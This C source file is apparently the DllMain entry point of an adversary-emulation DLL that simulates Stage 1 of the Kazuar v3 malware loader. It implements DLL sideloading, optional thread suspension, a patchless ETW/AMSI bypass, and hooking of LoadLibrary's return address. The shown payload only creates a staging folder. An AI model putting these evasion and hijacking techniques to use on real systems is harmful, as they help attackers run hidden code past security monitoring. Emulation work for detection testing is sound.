// dllmain.c — Kazuar v3 Loader Simulation Entry Point
// Simulates Stage 1: MFC Satellite DLL Sideloading chain
// hpbprndi.exe -> hpbprndiLOC.dll (this DLL)
#include "global.h"

BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpvReserved) {
    if (fdwReason != DLL_PROCESS_ATTACH)
        return TRUE;

    DebugLog("====== Kazuar v3 Loader Simulation — Stage 1 ======");

    // --- Step 0: Suspend other threads (optional evasion) ---
#ifdef ENABLE_THREAD_SUSPEND
    DebugLog("[Stage1] Step 0: Suspending other threads...");
    SuspendOtherThreads();
#endif

    // --- Step 1: Patchless ETW/AMSI bypass (optional evasion) ---
#if defined(ENABLE_ETW_BYPASS) || defined(ENABLE_AMSI_BYPASS)
    DebugLog("[Stage1] Step 1: Setting up patchless ETW/AMSI bypass...");
    BOOL bEtw = FALSE, bAmsi = FALSE;
#ifdef ENABLE_ETW_BYPASS
    bEtw = TRUE;
#endif
#ifdef ENABLE_AMSI_BYPASS
    bAmsi = TRUE;
#endif
    if (!SetupPatchlessBypass(bEtw, bAmsi)) {
        DebugLog("[-] Patchless bypass setup failed — continuing anyway");
    }
#endif

    // --- Step 2: Control Flow Redirection (core technique) ---
#ifdef ENABLE_CONTROL_FLOW_REDIRECT
    DebugLog("[Stage1] Step 2: LoadLibrary Control Flow Redirection...");

    DebugLog("  2a. Get address near target (TargetFunction)");
    TargetFunction();

    DebugLog("  2b. Search for target address");
    g_pTargetAddress = (UINT_PTR)SearchTargetAddress((LPCVOID)g_pNearTargetAddress);
    if (!g_pTargetAddress) {
        DebugLog("[-] Failed to find target address — aborting");
        goto done;
    }

    DebugLog("  2c. Get LoadLibrary return address via stack walk");
    g_pReturnLoadLibrary = GetLoadLibraryReturnAddress();
    if (!g_pReturnLoadLibrary) {
        DebugLog("[-] Failed to get LoadLibrary return address — aborting");
        goto done;
    }

    DebugLog("  2d. Save original bytes at return address");
    g_lpSavedBytes = SaveOriginalBytes((LPCVOID)g_pReturnLoadLibrary, 13);
    if (!g_lpSavedBytes) {
        DebugLog("[-] Failed to save original bytes — aborting");
        goto done;
    }

    DebugLog("  2e. Hook return address (MOV R10 + CALL R10)");
    if (!HookAtAddress((LPVOID)g_pReturnLoadLibrary, (LPVOID)g_pTargetAddress)) {
        DebugLog("[-] Hook failed — aborting");
        goto done;
    }

    // When LoadLibrary returns, control goes to TargetFunction() -> UnhookAtAddress() + MainRedirectTargetFunction()
    // MainRedirectTargetFunction() is where COM folder creation happens (if enabled)
#else
    // No control flow redirection — run COM folder directly
    DebugLog("[Stage1] Control flow redirection disabled — running payload directly");
#ifdef ENABLE_COM_FOLDER
    CreateFolderViaCOM(L"C:\\", L"KazuarSimStaging");
#endif
    DebugLog("[*] Stage 1 simulation complete (no CFR)");
#endif

done:
    // --- Step 3: Resume threads ---
#ifdef ENABLE_THREAD_SUSPEND
    DebugLog("[Stage1] Step 3: Resuming threads...");
    ResumeOtherThreads();
#endif

    DebugLog("====== Kazuar v3 Loader Simulation — DllMain done ======");
    return TRUE;
}
